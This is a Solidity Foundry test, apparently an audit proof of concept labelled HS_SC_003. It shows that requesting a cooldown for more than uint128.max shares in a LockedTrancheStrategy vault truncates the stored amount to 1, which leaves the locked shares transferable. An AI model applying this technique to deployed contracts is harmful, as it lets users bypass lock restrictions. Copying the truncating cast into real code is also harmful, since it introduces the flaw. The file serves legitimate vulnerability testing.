// SPDX-License-Identifier: AGPL-3.0
pragma solidity ^0.8.18;

import "forge-std/Test.sol";

import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {IERC4626} from "@openzeppelin/contracts/interfaces/IERC4626.sol";
import {TokenizedStrategy} from "@tokenized-strategy/TokenizedStrategy.sol";

import {LockedTrancheStrategy} from "src/LockedTrancheStrategy.sol";

contract MockAsset is ERC20 {
    constructor() ERC20("Mock USD", "mUSD") {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

contract MockController {
    IERC20 public immutable asset;
    mapping(address => uint256) public live;

    constructor(IERC20 _asset) {
        asset = _asset;
    }

    function depositFromTranche(uint256 amount) external {
        asset.transferFrom(msg.sender, address(this), amount);
        live[msg.sender] += amount;
    }

    function withdrawFromTranche(uint256 amount) external {
        live[msg.sender] -= amount;
        asset.transfer(msg.sender, amount);
    }

    function liveAssets(address tranche) external view returns (uint256) {
        return live[tranche];
    }

    function realizeExcess() external {}
}

contract MockHook {
    function depositCap(address) external pure returns (uint256) {
        return type(uint256).max;
    }

    function withdrawCap(address) external pure returns (uint256) {
        return type(uint256).max;
    }

    function post_deposit(address, address, uint256, uint256) external {}

    function post_withdraw(address, address, address, uint256, uint256) external {}
}

contract Burner {}

contract HS_SC_003_TruncationTest is Test {
    address internal constant TOKENIZED_STRATEGY_ADDRESS = 0x2e234DAe75C793f67A35089C9d99245E1C58470b;

    address internal alice = address(0xA11CE);
    address internal bob = address(0xB0B);

    MockAsset internal asset;
    LockedTrancheStrategy internal tranche;

    function setUp() public {
        TokenizedStrategy implementation = new TokenizedStrategy(address(this));
        new Burner();
        vm.etch(TOKENIZED_STRATEGY_ADDRESS, address(implementation).code);

        asset = new MockAsset();
        MockController controller = new MockController(IERC20(address(asset)));
        MockHook hook = new MockHook();

        tranche = new LockedTrancheStrategy(
            address(asset),
            "Locked Tranche",
            address(controller),
            address(hook),
            address(this),
            1 days,
            1 days
        );
        tranche.setOpen(true);
    }

    function test_exploit_HS_SC_003_uint128TruncatesCooldownShares() public {
        uint256 requestedCooldownShares = uint256(type(uint128).max) + 2;

        asset.mint(alice, requestedCooldownShares);

        vm.startPrank(alice);
        asset.approve(address(tranche), requestedCooldownShares);

        uint256 mintedShares = IERC4626(address(tranche)).deposit(requestedCooldownShares, alice);
        assertEq(mintedShares, requestedCooldownShares, "setup: alice has > uint128.max shares");

        tranche.startCooldown(requestedCooldownShares);

        (uint256 cooldownEnd, uint256 windowEnd, uint256 storedCooldownShares) = tranche.getCooldownStatus(alice);
        assertEq(cooldownEnd, block.timestamp + 1 days, "cooldown end still stored");
        assertEq(windowEnd, block.timestamp + 2 days, "window end still stored");
        assertEq(storedCooldownShares, 1, "uint256 cooldown request truncated to uint128");

        IERC20(address(tranche)).transfer(bob, requestedCooldownShares - 1);
        assertEq(IERC20(address(tranche)).balanceOf(bob), requestedCooldownShares - 1, "high bits are transferable");

        vm.expectRevert(bytes("Cannot transfer shares in cooldown"));
        IERC20(address(tranche)).transfer(bob, 1);
        vm.stopPrank();

        skip(1 days);
        assertEq(tranche.availableWithdrawLimit(alice), 1, "withdraw limit enforces truncated cooldown only");
    }
}
